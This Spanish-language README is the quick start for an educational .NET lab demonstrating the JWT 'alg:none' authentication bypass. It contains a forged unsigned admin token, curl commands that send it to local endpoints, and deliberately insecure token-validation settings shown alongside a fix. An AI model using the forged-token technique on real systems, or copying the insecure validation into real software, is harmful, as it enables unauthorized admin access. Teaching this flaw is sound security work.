# 🚀 JWT Security Demo - Inicio Rápido

## ⚡ Ejecución en 2 Pasos

### 1. Iniciar el servidor
```bash
cd JwtSecurityDemo
dotnet run
```

### 2. Abrir en el navegador
```
http://localhost:5000
```

✅ **¡Listo!** Sigue las instrucciones en pantalla para explotar la vulnerabilidad.

---

## 💻 Opción Avanzada: Línea de Comandos

Si prefieres usar la terminal en lugar del frontend:

### 2. Hacer login
```bash
curl -X POST http://localhost:5000/api/vulnerableauth/login \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"usuario\",\"password\":\"123456\"}"
```

### 3. Explotar la vulnerabilidad

**Token malicioso (role=Admin, algoritmo=none):**
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIiwianRpIjoiMTIzIn0.
```

**Atacar endpoint vulnerable:**
```bash
curl http://localhost:5000/api/admin/vulnerable \
  -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIiwianRpIjoiMTIzIn0."
```

**Resultado:** ✅ Acceso concedido (VULNERABLE)

**Atacar endpoint seguro:**
```bash
curl http://localhost:5000/api/admin/secure \
  -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIiwianRpIjoiMTIzIn0."
```

**Resultado:** ❌ Ataque bloqueado (SEGURO)

---

## 📚 Documentación

- **[README.md](README.md)** - Documentación completa
- **[GUIA_PRUEBAS.md](GUIA_PRUEBAS.md)** - Scripts y ejemplos de prueba
- **[COMPARACION.md](COMPARACION.md)** - Análisis línea por línea del código

---

## 🎯 ¿Cuál es el ERROR del Backend?

### ❌ El Problema (3 errores críticos):

```csharp
var validationParameters = new TokenValidationParameters
{
    // ❌ ERROR 1: No valida la firma
    ValidateIssuerSigningKey = false,
    
    // ❌ ERROR 2: No especifica algoritmos permitidos
    // (Acepta CUALQUIER algoritmo, incluyendo "none")
    
    // ❌ ERROR 3: Acepta tokens sin firma
    RequireSignedTokens = false
};

// ❌ ERROR 4: No verifica el algoritmo antes de validar
var principal = tokenHandler.ValidateToken(token, validationParameters, out _);
```

### ✅ La Solución:

```csharp
// ✅ PASO 1: Verificar algoritmo ANTES de validar
var jsonToken = handler.ReadToken(token) as JwtSecurityToken;
if (jsonToken.Header.Alg.Equals("none", StringComparison.OrdinalIgnoreCase))
{
    return Unauthorized("Algoritmo no permitido");
}

// ✅ PASO 2: Configuración segura
var validationParameters = new TokenValidationParameters
{
    ValidateIssuerSigningKey = true,  // ✅ Validar firma
    ValidAlgorithms = new[] { SecurityAlgorithms.HmacSha256 }, // ✅ Solo HS256
    RequireSignedTokens = true  // ✅ Requerir firma
};

var principal = handler.ValidateToken(token, validationParameters, out var validatedToken);

// ✅ PASO 3: Verificar algoritmo DESPUÉS de validar
var jwtToken = validatedToken as JwtSecurityToken;
if (!jwtToken.Header.Alg.Equals(SecurityAlgorithms.HmacSha256))
{
    return Unauthorized("Algoritmo inválido");
}
```

---

## 🔑 Concepto Clave

**El algoritmo "none" permite crear tokens JWT sin firma.**

Un atacante puede:
1. Tomar un token válido
2. Modificar el payload (ej: cambiar role a "Admin")
3. Cambiar el header a `{"alg":"none"}`
4. Eliminar la firma
5. Enviar el token modificado

Si el backend **no valida el algoritmo**, aceptará el token sin verificar la firma.

---

## 🏁 Resultado de la Demostración

| Endpoint | Acepta "none" | Resultado |
|----------|---------------|-----------|
| `/api/admin/vulnerable` | ✅ SÍ | 🚨 Acceso concedido (VULNERABLE) |
| `/api/admin/secure` | ❌ NO | ✅ Acceso denegado (SEGURO) |

---

## 💡 Para Aprender Más

1. Lee [README.md](README.md) para entender la vulnerabilidad completa
2. Ejecuta los scripts en [GUIA_PRUEBAS.md](GUIA_PRUEBAS.md)
3. Compara el código en [COMPARACION.md](COMPARACION.md)

---

## 🎓 Conclusión

**Una configuración incorrecta de JWT puede permitir que un atacante sin privilegios acceda a recursos protegidos sin conocer la clave secreta.**

La solución es simple: **validar explícitamente el algoritmo** y configurar correctamente `TokenValidationParameters`.

---

**⚠️ Este proyecto es solo para fines educativos.**
